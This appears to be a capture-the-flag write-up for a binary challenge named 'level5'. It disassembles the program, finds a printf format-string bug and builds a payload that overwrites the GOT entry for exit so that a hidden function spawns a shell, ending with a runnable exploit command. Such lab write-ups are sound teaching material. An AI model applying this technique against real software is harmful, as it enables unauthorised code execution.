# Assembly Analysis for level5

## 1. `main` Function — Calls `n`

```assembly
0x08048504 <+0>:    push   ebp
0x08048505 <+1>:    mov    ebp,esp
0x08048507 <+3>:    and    esp,0xfffffff0
0x0804850a <+6>:    call   0x80484c2 <n>
0x0804850f <+11>:   leave
0x08048510 <+12>:   ret
```

- `main` does nothing except call a function named `n`.

## 2. `n` Function — `fgets()`, an Unsafe `printf()`, Then `exit()`

```assembly
0x080484c2 <+0>:    push   ebp
0x080484c3 <+1>:    mov    ebp,esp
0x080484c5 <+3>:    sub    esp,0x218
0x080484cb <+9>:    mov    eax,ds:0x8049848
0x080484d0 <+14>:   mov    DWORD PTR [esp+0x8],eax
0x080484d4 <+18>:   mov    DWORD PTR [esp+0x4],0x200
0x080484dc <+26>:   lea    eax,[ebp-0x208]
0x080484e2 <+32>:   mov    DWORD PTR [esp],eax
0x080484e5 <+35>:   call   0x80483a0 <fgets@plt>
0x080484ea <+40>:   lea    eax,[ebp-0x208]
0x080484f0 <+46>:   mov    DWORD PTR [esp],eax
0x080484f3 <+49>:   call   0x8048380 <printf@plt>
0x080484f8 <+54>:   mov    DWORD PTR [esp],0x1
0x080484ff <+61>:   call   0x80483d0 <exit@plt>
```

- `fgets()` reads input into a local buffer, then `printf()` is called
  directly on that buffer with no format string of its own:
  ```c
  printf(buf);
  ```
  — the same class of vulnerability as `level3`/`level4`.
- Unlike those levels, there is **no comparison / conditional branch** here:
  execution always falls through to `exit()` right after `printf()`.
- Since the program terminates immediately via `exit()`, **overwriting the
  saved return address (EIP)** is useless here — control never reaches a
  `ret` that would use it. A different target is needed.

## 3. A Hidden Function: `o`

```text
(gdb) info functions
...
0x080484a4  o     <-- never called anywhere in the program
0x080484c2  n
0x08048504  main
```

```assembly
0x080484a4 <+0>:    push   ebp
0x080484a5 <+1>:    mov    ebp,esp
0x080484a7 <+3>:    sub    esp,0x18
0x080484aa <+6>:    mov    DWORD PTR [esp],0x80485f0
0x080484b1 <+13>:   call   0x80483b0 <system@plt>
0x080484b6 <+18>:   mov    DWORD PTR [esp],0x1
0x080484bd <+25>:   call   0x8048390 <_exit@plt>
```

- `o` calls `system()` on a fixed string, then exits — this is the target to
  reach, equivalent to the shell-spawning functions in earlier levels.

## 4. Why EIP Overwrite Doesn't Work Here — The GOT Instead

- Since `n` always calls `exit()` right after `printf()`, there is no `ret`
  left to hijack by the time an overwritten return address would matter.
- Instead, the exploit targets the **GOT (Global Offset Table)**: the table
  of resolved addresses that PLT stubs (like `exit@plt`) jump through to
  reach the real library function.
- If the GOT entry for `exit` is overwritten with the address of `o`, then
  when `n` calls what it believes is `exit()`, execution is redirected to
  `o` instead — without ever needing to touch EIP or a return address.

## 5. Locating the Input Buffer's Position on the Stack

```text
$ python -c 'print "BBBB"+" %x"*5' | ./level5
BBBB 200 b7fd1ac0 b7ff37d0 42424242 20782520
```

- `"BBBB"` (`0x42424242`) appears at the **4th** `%x` position, meaning the
  format string's own input buffer occupies argument position 4.

## 6. Finding the GOT Address of `exit`

```text
(gdb) info function exit
0x080483d0  exit@plt

(gdb) x/i 0x080483d0
0x80483d0 <exit@plt>: jmp DWORD PTR ds:0x8049838
```

- `exit@plt` is a stub that jumps through the address stored at
  `0x8049838` — this is the GOT entry that resolves to the real `exit()`.
- **This is the write target**: overwriting the value stored at
  `0x8049838` changes where calls to `exit()` actually go.

## 7. Finding the Address of `o`

```text
(gdb) info function o
0x080484a4  o
```

- `0x080484a4` is the value that will be written into the GOT entry.

## 8. Computing the Value to Write

- `0x080484a4` in decimal is `134513828`.
- Since the GOT address itself (4 bytes) is already printed before `%n`
  executes, the width needed is:
  ```
  134513828 - 4 = 134513824
  ```
- As in `level4`, a `printf()` width specifier (`%134513824d`) inflates the
  output byte count cheaply instead of sending that many literal bytes.

## 9. Building the Exploit Payload

```text
$ python -c 'print "\x38\x98\x04\x08"+"%134513824d%4$n"'
```

- `\x38\x98\x04\x08` — GOT address of `exit` (`0x08049838`, little-endian).
- `%134513824d` — inflates the running output count to `134513828` total
  (`4` address bytes + `134513824`).
- `%4$n` — writes that count (`134513828` = `0x080484a4`, the address of
  `o`) into the address supplied as argument 4 (the GOT entry for `exit`).

## 10. Execution

```text
$ (python -c 'print "\x38\x98\x04\x08"+"%134513824d%4$n"' ; cat -) | ./level5
```

- After the format string overwrites the GOT entry, `n`'s call to `exit()`
  (`call exit@plt`) now resolves to `o` instead.
- `o` calls `system()`, spawning a shell.
- `( payload ; cat - )` sends the exploit first, then keeps stdin open so
  commands can be typed into the spawned shell.

## Conclusion

`level5` has the same root format-string vulnerability as `level3`/`level4`,
but `exit()` runs unconditionally right after `printf()`, so overwriting a
return address is not viable. Instead, the exploit overwrites the GOT entry
for `exit` — found by disassembling `exit@plt` — with the address of the
unused `o` function, using the same width-specifier trick from `level4` to
write a large value efficiently. When the program later "calls `exit()`", it
actually jumps to `o`, which spawns a shell via `system()`.

**Exploit:**
```bash
(python -c 'print "\x38\x98\x04\x08"+"%134513824d%4$n"' ; cat -) | ./level5
```
